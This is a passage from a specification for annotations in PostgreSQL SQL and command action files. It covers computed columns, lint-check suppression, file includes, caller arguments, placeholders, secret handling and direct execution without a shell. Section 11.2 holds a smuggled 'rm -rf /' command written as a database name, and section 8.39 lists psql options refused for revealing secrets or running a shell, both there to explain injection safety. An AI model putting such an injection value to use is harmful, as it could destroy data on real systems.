- A line with no head, no `=` or nothing after the `=`, or a head that
  is not a list of names and `column(...)` targets, MUST be diagnosed
  and the line ignored.
- A formula that does not compile MUST be diagnosed and the line
  ignored; a formula that fails on a row MUST leave that cell as the
  server sent it.
- A name or a type the result does not have formats nothing; an
  implementation that knows the result SHOULD say so.
- Query kind only: a command action answers in a terminal, with no
  result to shape.

### 8.36 `@computed <column> [at start|at end|after <column>|before <column>] = <formula>`

Adds a column to this query's result, computed by a FORMULA from each
row:

```
-- @computed "row #" at start = ctx.i + 1
-- @computed per_minute after length = row.rental_rate / row.length
select * from film;
```

The head names the new column as `@format` names one (bare, folded to
lower case, or in double quotes, taken exactly) and, optionally, where
it goes: `at start` (first), `at end` (last, the default), `after
<column>` or `before <column>` (beside a column of the result, named the
same way; a name the result does not have places it at the end). Then
an `=` and the formula, read as for `@format` (8.35), with `value`
undefined (a computed column has no cell of its own) and `ctx.prev` the
value this column computed on the row above, which is what makes a
running total. The value a formula returns is the column's value on that
row: later `@computed` columns and the next row's `prevRow` read it.

The header the line sits in sets its reach as for `@format`; several
lines ADD UP, each column placed in the order written. The same
requirements hold, with the head's place words: a placement that is not
one of the four MUST be diagnosed and the line ignored. Query kind only.

### 8.37 `@allow <check> [, <check> ...]`

Quiets what an implementation marks before a statement runs, where what
it flags is meant. An implementation MAY read a statement's text for
likely mistakes, without running it, and mark what it finds beside the
text, in a list of problems, or both; it names each such check by an
identifier. It MAY also ask a server to check a statement without
running it (a parse, a describe) and mark the server's verdict the same
way. This annotation names the checks, and the verdicts by their
SQLSTATE, that the file's author has judged and wants left unmarked:

```sql
-- @allow join-repeats
select c.first_name, r.rental_date
from customer c join rental r on r.customer_id = c.customer_id;
```

```sql
-- @allow 42P01
select * from staging_orders;  -- created by another script before this one runs
```

In the file's header (7) it reaches every statement of the file; in the
comment run above a statement, that statement alone. Several lines add
up, and an identifier may repeat harmlessly. An identifier is a check
or a SQLSTATE: five letters or digits (`42P01`, `42703`), compared in
any case, naming the verdicts of that code a server returns when it is
asked to check the statement without running it. The checks this
version names, each one an implementation MAY offer:

| Check | What it marks |
|---|---|
| `join-repeats` | a join that may repeat the rows before it (the joined table matched on no unique key), an aggregate over the rows a join repeats, and two one-to-many joins multiplying each other |
| `null-comparison` | a comparison NULL defeats: `= NULL`, `<> NULL`, `NOT IN` over a list or a subquery that can hold NULL, `<>` or `=` between two columns that can both be NULL |
| `missing-comma` | a select list item whose alias, written without `AS`, reads like a forgotten comma |
| `missing-semicolon` | two statements with no semicolon between them |
| `setting` | a configuration parameter the server does not have, or one that cannot be changed where the statement changes it (`SET` of a parameter that takes a restart) |
| `json-update` | a change of one part of a JSON document (`jsonb_set`, `||`, `-`, `#-`, a subscript) in an `UPDATE`, which writes a new copy of the whole document |
| `security-definer` | a `SECURITY DEFINER` routine that does not pin `search_path` with `pg_temp` last, or whose `EXECUTE` the script never revokes from `PUBLIC` |
| `volatility` | a `CREATE FUNCTION` that declares no volatility although its body only reads (`STABLE`, or `IMMUTABLE` when it reads nothing but its arguments), or whose declared `IMMUTABLE` or `STABLE` claims more than the body keeps (it reads a table, reads the session, changes data or calls a volatile function) |
| `outer-column` | a column in the select list of an `IN`, `ANY`, `ALL` or scalar subquery that the subquery's own tables do not have, so it reads the outer query's |
| `left-join-undone` | a `WHERE` condition on a `LEFT JOIN`ed table's columns that no row without a match passes (a comparison, `BETWEEN`, `IN`, `LIKE`, `IS NOT NULL`), so the query returns what a `JOIN` would |
| `join-condition` | tables a query pairs row by row with nothing tying them: comma separated tables no `WHERE` condition joins, a `JOIN` whose `ON` never reads the joined table or nothing before it, an `UPDATE ... FROM` or `DELETE ... USING` whose `WHERE` never ties the extra table to the target |
| `insert-order` | an `INSERT ... SELECT` item whose name is another target column than the one it lands in by position |
| `ddl-locks` | DDL that blocks a table's readers or writers while it works: `CREATE INDEX`, `DROP INDEX`, `REINDEX` or `REFRESH MATERIALIZED VIEW` without `CONCURRENTLY`, a foreign key or `CHECK` added without `NOT VALID`, a primary key or unique constraint added without `USING INDEX`, a column type change, `SET NOT NULL`, a column added with a volatile default, `VACUUM FULL`, `CLUSTER` |
| `null-concat` | a text column that can hold NULL joined with `\|\|`, which makes the whole string NULL |
| `window-frame` | a window with `ORDER BY` and no frame, which ends at the current row: `last_value` and `nth_value` that miss the rows after it, a running aggregate that gives equal rows one value |
| `window-order` | a window function that depends on an order the window does not give: none written, or one in which rows can be equal |
| `atomic-body` | a `LANGUAGE sql` function or procedure whose body is a string although it could be written as `BEGIN ATOMIC` (or `RETURN` an expression), parsed and bound when it is created |
| `search-path` | a table, view or foreign table named without its schema where more than one schema on the connection's search path has a relation of that name (a temporary one included), so the name reads the first and another search path reads another |

An implementation that runs checks written by others (an extension, a
plugin) names each `<source>/<check>`: the source's identifier, a slash,
the check's (`naming-checks/case`), both in lower case letters,
digits and hyphens, the source's also dots and underscores. Such an
identifier quiets that check as one of the table's is quieted.

Requirements:

- A quieted check MUST NOT mark anything in the statements the line
  reaches, on any surface where the implementation reports that check.
  Nothing else changes: what runs, and how, never depends on this
  annotation.
- A SQLSTATE quiets the server's verdicts of that code that the
  implementation obtained by checking the statement WITHOUT running it,
  and nothing else: what a RUN reports (an error or a warning the server
  returns for executing the statement) MUST NOT be quieted by it, and a
  verdict of another code still marks.
- An implementation MUST NOT quiet a mark by any record kept outside the
  file (a dismissal stored for one user or one session): what is
  quieted is what the file says, for everyone who reads it.
- An identifier that is neither a check the implementation knows nor a
  SQLSTATE MUST be diagnosed and ignored; the other identifiers on the
  line still apply. A line naming nothing MUST be diagnosed. A
  `<source>/<check>` identifier whose source the implementation does not
  have (not installed, not loaded yet) MUST be accepted silently: the file
  may be read where it is; one whose source it has without that check
  SHOULD be diagnosed.
- An implementation that offers none of these checks MUST accept and
  ignore the annotation.

### 8.38 `@include <path> [<key>=<value> [, <key>=<value> ...]]`

Runs the statements of another SQL file where the line stands, as if
they were written there. It is psql's `\ir` made part of the file's
comments, so that the same statements kept in one file serve many
scripts, and the same statements serve many connections of one script
(8.25's sections) without being written again:

```sql
-- # north
-- @connection north
-- @include companies.sql $company='North'
-- @include readings.sql

-- # south
-- @connection south
-- @include companies.sql $company='South'
-- @include readings.sql
```

The line is POSITIONAL, as a section's `@connection` (8.25): a `--`
line comment of its own standing between two statements. A line inside
a statement includes nothing; a line inside a string, a quoted name or a
function body is inside its statement whatever the line above it ends
with. The file's text is put in place after the
line before anything runs, and every way of running the file runs the
text so made, in the order it is written; the file itself is not
changed, and the included file is read anew on every run.

The PATH is the first word of the value, or a quoted string (`"top
10.sql"`) when it holds spaces, and names a `.sql` file. It is read
relative to the folder of the file the line stands in; an implementation
that keeps scripts in more than one place MAY name those places by
prefixes of its own, which start the path at the top of that place (the
reference implementation: `~files/` for the workspace's files,
`~scripts/` for the workspace's scripts, `~global/` for the scripts
every workspace shares). A path MUST NOT leave the place it starts in:
an absolute path, a path that climbs above the top with `..`, and any
other form the implementation does not define MUST be diagnosed.

After the path come VALUES for the included file's parameters, written
as `@inputs` writes a parameter's (8.30): a key as the included file's
statements spell the parameter (`$1`, `$name`, `:name`, `{name}`) and a
value the SQL way. They answer the included file's statements and, in
turn, the files it includes, unless an include line there gives the key
its own value. They answer nothing else: the including file's own
statements, and the files its other include lines name, never see them.

Requirements:

- An included statement's parameters MUST be answered from its include
  line's values, then from the included file's own `@inputs` lines (its
  defaults, read as in that file), and from nothing else: the including
  file's `@inputs`, a form's answers and remembered answers MUST NOT
  reach it. A parameter nothing answers MUST stop the run before its
  first statement, with the reason; an implementation MUST NOT ask for
  it in a form (the line is the one place that says which file it is
  for) and MUST NOT bind NULL in its place. A value MUST travel BOUND,
  never written into the text that runs.
- Every include line of the text a run takes MUST be read before
  anything runs. A file that does not exist or cannot be read, a path
  that is not allowed, a file that includes itself (directly or through
  others, said with the chain), and a nesting deeper than the
  implementation's limit (at least 16) MUST each refuse the whole run,
  naming the file and the line.
- The included statements run on the connection of the section the
  line stands in. An included file MUST NOT name a connection: a
  `@connection` line standing between its statements MUST refuse the
  run. Its other annotations MUST NOT be read, save its `@inputs`
  defaults above, which MUST be read as the implementation reads a
  file's own `@inputs` (the same reader, under the same conditions); its
  `@include` lines include in turn, relative to its own folder. Only a
  line between statements is an annotation: a line inside a statement
  (in a string, a quoted name, a function body, or between its words) is
  that statement's text, MUST NOT be read as an annotation, and MUST run
  exactly as the included file holds it.
- In a file whose statements run on several connections (8.25's
  sections), every included statement's parameters MUST be answered
  before the first statement of the first section runs: a parameter
  nothing answers in a later section stops the run as one in the first
  does.
- A run of the line alone (a selection holding it, or the caret on it
  where the implementation runs the statement under the caret) runs the
  included file's statements.
- An implementation that says where a run's statement or message
  stands MUST say an included statement's file and line, never a place
  in the including file.
- What the including file states about its run holds for the included
  statements as for its own (`@readonly`, `@confirm-writes`).
- An action (a query extension) carries its statements itself: an
  implementation MAY refuse the annotation in one, and one that does
  MUST diagnose it rather than ignore it.

### 8.39 `@args`

Lets whoever RUNS a command action add arguments to its command, the
way a program takes them after its name. An implementation that runs
actions from a terminal or a command line passes what follows the
action's name there; one that runs them from a button or a menu MAY
offer a way to type them.

```
# @description An interactive psql on this connection
# @args
# @env PGPASSWORD={password}
psql --host={host} --port={port} --username={user} --dbname={db} --no-password
```

Run with `--csv -c "select 1"`, this starts psql with those three
arguments after the file's own.

Requirements:

- The annotation takes no value; a value MUST be diagnosed.
- A caller's arguments MUST be appended after the command's last
  argument, each one argv element as given (12.1), and MUST NOT be
  expanded as placeholders (11.2): a brace in them is a brace. They
  MUST NOT reach the environment, the completion hooks or any other
  annotation's value.
- An action without the annotation MUST refuse to run with arguments,
  rather than drop them.
- The arguments are the CALLER's, and the program they reach holds the
  connection's secret in its environment (11.3). An implementation MUST
  judge them before the program starts, reading them as the program
  reads its options: short and long forms, a value attached
  (`-cVALUE`, `--command=VALUE`) or in the next element, grouped
  switches (`-tA`), an unambiguous prefix of a long name, and `--`
  ending the options. A prefix several options share MUST be judged as
  the most restricted of them. Then:
  - An argument that chooses the CONNECTION MUST be refused: an option
    naming the host, the port, the user, the database or a password
    prompt, a positional database or user name, a connection string in
    any argument. The action runs on the connection it was run on
    (12.4).
  - An argument that could make the program reveal the secret or run a
    shell MUST be refused. For `psql`: a file of commands (`-f`), a
    backslash command other than those that only read the catalog (the
    `\d` family, `\l`, `\sf`, `\sv`, `\conninfo`, `\h`, `\?`,
    `\lo_list`), more than one backslash command in one argument, an
    output or log file that is a `|command`, a backquote in a backslash
    command or a variable, a prompt variable (`PROMPT1` to `PROMPT3`).
  - An argument that runs SQL (psql's `-c` with SQL, which reaches the
    server past whatever the implementation guards its own runs with),
    writes a file, changes what a restore writes into the database, or
    is not known to the implementation, SHOULD be confirmed by the
    person before the program starts when a PROGRAM gave it rather than
    the person themselves. An implementation that cannot tell the two
    apart MUST treat the arguments as a program's.
- When the arguments are a program's, an implementation that starts
  `psql` SHOULD start it without the user's start-up file (`-X`), which
  another program could have written.
- A refusal MUST name the argument and why, and MUST run nothing.

### 8.40 `@link <path> [<parameter>=<value> [, <parameter>=<value> ...]] [as <title>]`

A door from a script's result to another file. It is read in a plain SQL
script alone; in an action it MUST be diagnosed.

```sql
-- @face result
select customer_id, name, city from customer order by name;

-- @link customer.sql $id=$customer_id as Details
-- @link new-customer.sql as New customer
```

- The path is written and resolved as `@include`'s (8.38). It names a
  `.sql` file.
- Each pair gives one of that file's parameters its value, named as either
  file spells it. A value `$column` is the clicked row's; any other is the
  text as it stands (6.4), an unquoted `NULL` the null value. A name the
  file does not ask for SHOULD be reported when the link is followed.
- The line belongs to the query it stands above, or to the nearest one
  before it when it stands after a query, among that query's buttons or
  after them.
- A link with a `$column` stands on every row, in the column of the
  buttons at `start` (8.22). One without stands above the result, as `@at
  top`.
- The title after `as` is the button's word; without it, the file's name
  without its extension.
- Following it opens the file with those parameters filled in, on the
  connection the row came from unless the file names its own (8.25). It
  MUST NOT run anything itself: whether the opened file runs is that file's
  own `@face` (8.24).

### 8.41 `@noedit`

The result's rows are changed by the file's own buttons alone. It takes no
value.

- An implementation that lets a person change, add, paste or delete rows
  in the presented grid MUST NOT offer it on this result. The buttons
  (8.18, 8.19), links (8.40), copying and export are untouched.
- In a plain SQL script the line belongs to the command below it, or to
  every result of the file when it stands in the header, set apart from the
  first command by a blank line.
- Above a button's command it has no meaning and SHOULD be diagnosed, and
  so SHOULD a value.
- It is presentation, not protection: nothing is refused by the server.
  `@readonly` (8.17) is the line that lets a file change nothing, its
  buttons included.
- An implementation whose grid edits nothing MUST accept and ignore it.

### 8.42 `@remember [<parameter> [, <parameter> ...]]`

The script's parameters open with the values it last ran with. It is read
in the header of a plain SQL script alone; in an action it MUST be
diagnosed.

```sql
-- @face result
-- @remember status
-- @var search "Name contains", ""
-- @var status "Status", "active"
```

- Alone it is about every parameter of the script; with names, about those,
  each spelled as the script spells it or bare. A name the script does not
  ask for SHOULD be diagnosed, and so SHOULD the line in a script that asks
  for none.
- What is remembered is what a RUN was given, never what was only typed.
  The values are the reader's own: they MUST NOT be written into the file,
  and they SHOULD stay on the computer they were given on.
- A value equal to the script's own answer SHOULD NOT be remembered, so a
  default its author changes later is seen.
- On a script's own face (8.24) a value a `@link` (8.40) gives wins over a
  remembered one, which wins over `@inputs` (8.30) and over a declaration's
  default. In a form that opens before a run, `@inputs` answers first and a
  remembered value fills in what it leaves.
- The implementation MUST offer a way back to the script's own values,
  which also forgets what was remembered.
- It changes nothing of when a script runs. One under `@face run` runs as
  it opens with the remembered values, under the same conditions.
- The inputs of a button's command are never remembered: they describe the
  clicked row.
- An implementation that keeps nothing MUST accept and ignore it.

## 9. Dependencies between annotations

Several annotations exist only in relation to another, and several
exclude each other. An implementation MUST enforce every relation
below, with the stated diagnostics and outcomes.

### 9.1 The scope and kind matrix

Each annotation belongs to these headers and kinds and nowhere else
(the annotations added after this matrix, `@for`, `@extension`,
`@inputs`, `@ask`, `@noask`, `@format`, `@computed`, `@remember`, the
`@format-*` family, `@readonly`, `@confirm-writes` and `@parse`, state their scope in
their own sections):

- `@description`, `@toolbar`, `@color`, `@face`, `@connection`,
  `@confirm`: both kinds, action scope (`@confirm` is also legal in the
  button scope; it means the same thing in either, "ask this first").
- `@refresh`, `@hide`, `@noedit`: query kind, action scope only.
- `@env`, `@args` and the completion hooks (the `@open-on-*` and
  `@alert-on-*` families, six annotations): command kind, action scope
  only (a command action has only that scope).
- The declarations (`@file`, `@dir`, `@var`): both kinds, both scopes
  (8.7); a command action has only the action scope.
- `@pick`: both kinds, both scopes (8.26), naming an asked `@var` of the
  same header or declaring one (9.7).
- `@choices`: both kinds, both scopes (8.33), naming an asked `@var` of
  the same header that has no `@pick`, or declaring one.
- `@help`: both kinds, both scopes (8.34), naming an input the same
  header asks for, or declaring one.
- `@inline`: query kind, both scopes (8.27), and only naming a value the
  same header's command binds (9.9).
- `@button`, `@open`, `@on`, `@at`: query kind, button scope only.
- `@link`: no action; a plain SQL script's queries (8.40).

A violation is diagnosed by axis: wrong scope says which header the
annotation wants ("belongs above a BUTTON's own command" / "belongs
above the ACTION's"); wrong kind says which kind carries it. The
annotation is then dropped from the header it sat in; it never leaks
into the other.

### 9.2 A button header requires exactly one of `@button` or `@open`

- Every command after the first MUST carry `@button` or `@open`; one
  without either is diagnosed and does not run (5.1).
- One command is one button: a SECOND `@button` (or second `@open`) in
  the same header MUST be diagnosed ("one is enough") and ignored.
- One command either acts or navigates: `@button` AND `@open` on the
  same header MUST be diagnosed ("it takes @button or @open, not both")
  and the second-read header line ignored.
- `@on`, `@at` and button-scope `@confirm` have meaning ONLY inside a
  header opened by `@button`/`@open`. Standing in the action's own
  header they are a scope violation (9.1). Standing in a later command's
  header that has no `@button`/`@open` at all, the header itself is
  invalid (this section) and the command does not run.

### 9.3 `@on` and `@at` exclude each other

- `@on` names the button's place by identity: the column IS the button.
  A button with `@on` therefore has no own column, and an `@at` on the
  same header says nothing: writing both MUST be diagnosed and the
  column named by `@on` wins.
- A button sits on ONE column: a second `@on` in the same header MUST
  be diagnosed and ignored.
- A column carries ONE button: two buttons declaring `@on` for the same
  column MUST be diagnosed and the second button dropped (one click
  cannot run two commands).
- `@on` naming a column the action does not PRESENT (never selected, or
  removed by `@hide`) has nowhere to be clicked: the button MUST fall
  back to a column of its own (placed by its `@at`, or the default) and
  the fallback MUST be diagnosed once.

### 9.4 `@refresh` interacts with `@confirm` and with run records

- An action-scope `@confirm` guards GESTURES. The `@refresh` timer's
  runs MUST NOT re-ask the question: the gesture that brought the
  answer on screen (and started the timer) already answered it. A timer
  that pops a modal every interval would make the two annotations
  mutually unusable. The same holds for the asked inputs (8.7): the
  timer's runs reuse the answers the gesture gave, and a timer with no
  answers yet waits for a gesture.
- The timer's runs SHOULD be left out of the chronological record
  (9.6): a timer's runs are routine. Gesture runs are always recorded.
- `@refresh` re-asks the step ON SCREEN (after a navigation, that step),
  not the action's root: a timer refreshes what is being read, never
  returns to the root.

### 9.5 `@hide` exists for references

`@hide` interacts with `$column` and `@on`; it has no meaning alone:

- A hidden column's value remains available to `$column` references and
  to `@confirm` text. That is what `@hide` is FOR: a value a button
  needs but nobody wants to read.
- A hidden column cannot host `@on` (9.3: not presented).
- A hidden column that no button command and no confirm text reads
  SHOULD be diagnosed: a column nothing uses is a column the query
  should not select.

### 9.6 The completion hooks, and the record

The completion hooks form two families of three, `@open-on-*` and
`@alert-on-*`, each with a `-on-success`, `-on-failure` and `-on-done`
member:

- Within a family, `-on-success` and `-on-failure` are complementary
  and MAY stand together, each naming its own outcome. `-on-done`
  covers every outcome the other two already name, so combining it with
  EITHER of them in the same family MUST be diagnosed: the specific
  annotations win and the `-on-done` line is ignored, whichever order
  the file wrote them in. The two families are independent of each
  other: an `@alert-on-done` says nothing about which `@open-on-*`
  lines may stand beside it.
- On any given exit, at most one member of each family fires: the one
  naming the outcome, or the family's `-on-done`.
- Action-scope `@confirm` and the completion hooks are independent: a
  hook does not imply a confirmation, and a confirmed command that
  fails still fires only the hooks that name failure or completion.
- The alert hooks supplement, and MUST NOT replace, the
  implementation's chronological record of what ran: an alert is
  transient, the record is not. The failure alert's text is
  the file's own message, never a substitute for the implementation's
  verbatim reporting of the failure itself.

### 9.7 Declarations open placeholders

An `@file`, `@dir` or `@var` line changes what other lines may say: the
name it declares is a placeholder everywhere in ITS OWN HEADER's
command and annotations (the command, `@env` values, `@var` values per
8.9's one-step rule, the completion hooks, `@confirm`), and nowhere
else: a button's declarations are the button's, the action's the
action's, each header read apart (7), so a name may be declared in
both. The dependency runs the whole header's length, not downward
only: a name declared below an
`@env` line (or below the `@var` value that uses it) still legitimizes
that use, because a header is read whole before anything is judged (7).
A `{name}` no registry entry and no declaring line accounts for stays
an unknown placeholder and is diagnosed as one. The three annotations
share one name space (8.8, 8.9); the ASKING lines (`@file`, `@dir`,
bare `@var`) ask in written order whichever annotation declared them,
a declared `@var` value asks for nothing, and every question precedes
`@confirm`, so a confirmation MAY name the very value that was given.
A `@pick` (8.26) depends on such a declaration the other way round: it
names an asked `@var` of its own header, wherever that line stands, and
declares one (as a bare `@var <name>`) when no line does; it is
diagnosed and dropped when the name is a declared value; its query
reads the row and the registry, never the header's own names. `@choices`
and `@help` declare a name no line declares the same way.

### 9.8 Buttons and the columns they name

- A `$column` reference or an `@on` names a column of THIS action's
  result. In a file with no `@open`, a button whose named columns the
  action's own command cannot supply can never run, and MUST be
  diagnosed before the button is used (a parser does not know the
  result's columns; the reference implementation says it after the
  first run, when they are known). An `@on` naming a column the same
  header's `@hide` hides is knowable from the file alone and MUST be
  diagnosed at parse time.
- Once a file navigates (`@open` present anywhere), a button belongs
  wherever its named columns exist: it appears on the answers that have
  them and is absent elsewhere. The same absence is then the file
  working as intended, and MUST NOT be diagnosed.
- A button that names no column does not depend on the row and applies
  to every answer.

### 9.9 `@inline` names what its own command binds

An `@inline` exists only in relation to a reference of the command under
the SAME header: a `$column` or `{placeholder}` that command holds. One
naming nothing there is diagnosed and ignored (8.27); the command's
other references are untouched. The kind vocabulary is closed (`literal`,
`identifier`), and a violation is diagnosed with both words offered.

### 9.10 `@for` opens the object placeholders

The four object placeholders (11.1) have a value only in an action an
object opened, and only an `@for` action is opened on an object. A
`{schema}`, `{name}`, `{object}` or `{type}` in a file that writes no
`@for` MUST therefore be diagnosed, wherever it stands (the command, an
`@env` value, a hook, a `@confirm`): the file asks for a value nothing
can supply. The same holds per family: `{column}` without a `column` word (plain
or typed) or a `value(...)` word, `{statement}` without `statement`, and `{value}`
without a `value(...)` word (8.28). A declared input of the same name (9.7) takes the name for
its own header as always, and is not this case. The dependency runs the
whole file's length: an `@for` line below the use legitimizes it.

## 10. Row references: `$column`

Inside a button command's SQL, `$column` is the clicked row's value of
that column. Two forms that look alike are not the same thing: an
annotation's ARGUMENT (`@on pid`) names a column, and needs no mark; a
`$name` inside free text marks the one word that is not prose. (`@on
$pid` is unmistakable, so the `$` is accepted and dropped; it is not the
form to teach.)

Normative requirements:

- A reference MUST be rewritten to a driver-level parameter (`$1..$n`
  for PostgreSQL) and the value MUST travel bound beside the statement.
  It MUST NOT be interpolated into the SQL text. The same column
  referenced twice
  reuses one parameter.
- References are read where CODE is: a `$` inside a string literal, a
  comment or a dollar-quoted body is left alone (PostgreSQL's own
  `$do$ ... $do$` is made of dollars and identifiers).
- A hand-written positional parameter (`$1`) MUST be diagnosed: the only
  values a button sends are the ones its references name.
- A reference naming a column the answer does not carry MUST be
  diagnosed when the button is used, with the name it got wrong.
- In `@confirm` text the reference stays literal in the file and is
  filled in when the question is asked: that value is a message, not
  code (8.21).
- An input's default or a declared value that is one reference and
  nothing else (`@var note "Note", "$note"`) is that cell: where it is
  NULL the value MUST be NULL, never the reference's own text. Inside a
  longer text a NULL adds nothing.

## 11. Placeholders: `{name}`

A placeholder is a value the application holds before the action runs.
They work in BOTH kinds, in commands and in the annotation values whose
subsections say so.

### 11.1 The registry

| From the connection | |
|---|---|
| `{host}` `{port}` `{db}` `{user}` | what it dials with; `{host}` and `{port}` in a command, where the program reaches the server (below) |
| `{sslmode}` | its sslmode, empty when it has none |
| `{conn}` | its display name |
| `{server}` | the server's major version number |
| `{password}` | its password; section 11.3 |

| From the clock | |
|---|---|
| `{year}` `{month}` `{day}` | 4 digits, then 2 and 2 |
| `{hour}` `{minute}` `{second}` | 2 digits each, 24-hour clock |
| `{date}` `{time}` `{timestamp}` | `2026-08-07`, `14-05-09`, `2026-08-07_14-05-09` |

| From the application | |
|---|---|
| `{mine}` | the directory of the user's own extensions on this machine (a command that reads or publishes them); empty when the application keeps none |

| From the object (`@for` actions, 8.28) | |
|---|---|
| `{schema}` | the object's schema, empty for a cluster object |
| `{name}` | its exact name; a routine's bare name |
| `{object}` | its qualified name, quoted as SQL needs it; a routine with its argument list |
| `{type}` | its type word (`table`, `view`, `function`, ...); `connection`, `file`, `directory`, `column`, `statement`, `value`, `my extension` for the application's own things (8.28) |
| `{column}` | the column's name, for an action opened on a result's column (`@for column`) or on one of its values (`@for value(...)`); `{schema}`, `{name}` and `{object}` are then the relation's |
| `{value}` | the cell's value as the server wrote it, for an action opened on one value (`@for value(...)`); a query action's alone, always bound |
| `{statement}` | the statement's text, for an action opened on a statement (`@for statement`); `{object}` is the same text |

In a command, `{host}` and `{port}` MUST name where the PROGRAM reaches
the server. When the application reaches it through a tunnel of its own
(an SSH tunnel it holds in its process), the server's host may be a name
only the tunnel's far end resolves: the implementation MUST then give the
command a forward on the local machine that leads through the tunnel,
listening on the loopback alone, open until the program exits, and
`{host}` and `{port}` its address.

`{time}` and `{timestamp}` use dashes rather than colons deliberately:
they are written into file names. The object placeholders are defined
only when an object opened the action (8.28, 9.10).

Beside the registry, an `@file`, `@dir` or `@var` line (8.7, 8.8, 8.9)
opens one more name for its own file alone; those sections own the
rules.

### 11.2 Expansion

What a placeholder becomes depends on the kind:

- In a **query**, it MUST be rewritten to a bound parameter, exactly as
  a `$column` reference is (10), a declared input's name (8.7 to 8.9)
  included. The same placeholder twice reuses its parameter. A command
  that uses none travels untouched. The one exception is a reference an
  `@inline` of the same header names (8.27): that value enters the text,
  quoted by the server itself, for the statements that bind nothing.
  In the action's OWN command (never a button's, whose `$name` is a row
  reference), an input MAY also be spelled the way a plain query
  carries a parameter: PostgreSQL's positional `$1`, `$name`, psql's
  `:name` and `:'name'` (bound like the rest) and psql's identifier
  `:"name"` (inlined, quoted by the server as an identifier). Such a
  spelling names an INPUT only, declared (8.7 to 8.9) or asked by its
  spelling when no line declared it; it never names a registry
  placeholder (`$db` is an input called db, `{db}` the database). An
  implementation MAY let the user switch these spellings off, in which
  case a hand-written `$1` beside a placeholder is diagnosed as before.
- In a **command**, it MUST expand into ONE argv element (12.1). An argv
  element is not a shell word: a database named `a b; rm -rf /` is one
  argument, and there is nothing to quote.

Expansion is ONE pass over the text the file wrote, a declared `@var`'s
value counting as that text (8.9): a value substituted from an input,
a row, an object or the registry MUST NOT be read again for
placeholders, so no value can bring a placeholder, the secret above
all, into the text.

Braces are read where code is, under the same lexer rule as `$`
references: an array literal (`'{a,b}'`), a JSON body and a regular
expression's `{2,3}` live inside strings, and strings are skipped whole.
A `{name}` nobody knows MUST be diagnosed, on its own line, and left
standing as text.

In a MESSAGE value (a `@confirm` question, an alert's text or title, a
completion hook's path) a placeholder expands as plain text: these are
read by a person or by a file system, not by a parser that could be
injected. Each expands where its asker holds the values: an alert and a
hook where the secret lives (8.10), a `@confirm` on the asking side
BEFORE anything runs, from the values that side already holds, among
which the secret never is (11.3): a `{password}` in a question MUST
never produce the password.

### 11.3 The secret

`{password}` MAY appear in a command action's `@env` value and NOWHERE
else. Not in an argv element (every process on the machine reads argv
through `ps`), not in SQL, not in a path or an alert text, and not
inside a `@var` value (8.9), whose name would smuggle it into all of
the above. A conforming parser MUST refuse it everywhere else, and an
executing implementation MUST refuse it AGAIN at the point of use,
where a client cannot talk around it. In a split implementation the
client never holds the secret: `@env` values are expanded by the server
in the process that starts the
program, and what returns to the client is the command line, secret
absent by construction.

## 12. Execution environment (command actions)

This section binds implementations that EXECUTE command actions.

### 12.1 Direct execution

A quote opened in the command and never closed MUST be diagnosed, as a
shell would refuse the line. Braces are placeholders wherever they
stand in a command, a quoted argument included: the command kind has
no lexer of its own, and `"{db}"` is the database's name in quotes.
A comment line between the continued lines of one command MUST NOT
join the command as arguments; an implementation SHOULD diagnose it.

The command MUST be executed directly, never handed to a shell. The
line is split into argv the way a shell splits words (quotes group and
vanish, `--flag="a b"` is one element) and the program is started with
that argv. Nothing a shell does beyond splitting may happen: no
globbing, no variable expansion, no pipes, no redirection. That is the
trade the format's safety is bought with, and it is why a placeholder
may hold any character a value can hold.

### 12.2 Environment

The process environment is the application's own plus the `@env` pairs,
expanded per 11.2 and 11.3. Secrets reach the program through the
environment and through nothing else.

### 12.3 Tool selection

No PostgreSQL client tool works reliably against a server newer than
itself. An implementation that knows the target server's version SHOULD
resolve a PostgreSQL tool name (`psql`, `pg_dump`, `pg_restore`,
`pg_dumpall`, `pg_isready`) to an installed version that suits it (the
oldest still new enough) and SHOULD refuse, naming the version to
install, when none is; a silent downgrade is not acceptable. Any other
program is looked up on `PATH` as usual.

### 12.4 A connection, or none

A command that uses any connection placeholder needs a connection and
MUST NOT run with empty values substituted; the implementation asks for
one or refuses with a diagnostic. A command that uses none is about the
machine and MUST NOT demand a connection. A file that names its
connection (`@connection`, 8.25) runs there and is never asked.

## 13. Security considerations

The format's security posture is structural rather than filtered:

- Data can never become code: row values and placeholders are bound
  parameters in SQL and single argv elements in commands (10, 11.2,
  12.1). There is no escaping to get wrong because there is no
  concatenation. A result cell's value (`@for value(...)`, 8.28) is the
  same case: bound, and never offered to a command at all.
- Secrets have exactly one channel: the environment of the child
  process, declared by `@env`, enforced in depth (11.3).
- Markup from the file is never rendered as received: the `@toolbar`
  icon is reassembled from a whitelist (8.4).
- No shell exists in the pipeline (12.1); an action file cannot express
  pipes, redirection or expansion, and a value cannot smuggle them in.
- A caller's arguments (8.39) are judged before the program starts: what
  chooses the connection or could reach the secret is refused from every
  caller, and what runs SQL or writes is confirmed when a program gave it.
- A command action is a program the implementation starts with the
  connection's secret in its environment, and another program on the
  same machine can write one. An implementation that runs a command
  action from a file it has not run before, or whose text changed since,
  SHOULD show what it runs and have the person confirm it first, and
  SHOULD remember the confirmation by the file's exact text. What it
  shows SHOULD be the command with every value the file supplies in
  place (each declared `@var`, 8.9), every `@env` line with its value
  and the connection it runs on, whole: a question cut short is a yes
  to what the person did not see, and an implementation that cannot
  show all of it SHOULD NOT take the yes there. Files the
  implementation verified itself (an installed package whose content it
  checks) MAY run without the question.
- What runs SHOULD be what was confirmed. An implementation split
  between a client and a server SHOULD have the executing side read the
  confirmed text itself and run what that text says (the program, its
  arguments, its `@env` lines, its hooks), taking from the client only
  what is given when it runs (the inputs, the object it was opened on,
  a caller's arguments, 8.39), and SHOULD refuse a request whose
  command says anything else.

## 14. Extensibility and versioning

### 14.1 Other vocabularies

The syntax of sections 5 through 7 is not tied to the action
vocabulary: it is a general way for a SQL or command file to speak
about itself, and the same construct already lives elsewhere.
NpgsqlRest's comment annotations (HTTP endpoint configuration, read
from `COMMENT ON` routine comments and from `.sql` files) are the same
idea carrying an API vocabulary: a keyword opening its comment line,
case-insensitive, the rest of the line its value. The dialects differ
today: the `@` prefix is optional there and REQUIRED here, and
unrecognized words pass in silence there (annotations share their
comment with documentation prose) while an unknown `@name` is
diagnosed here. The reference implementation itself already carries a
second vocabulary over the lenient dialect: plain SQL files that are
not actions may declare a presentation profile (`@description`,
`@color`, the `@format-*` family, `@readonly`, `@confirm-writes`,
`@parse`, `@extension`, `@include`, and `@connection` with this
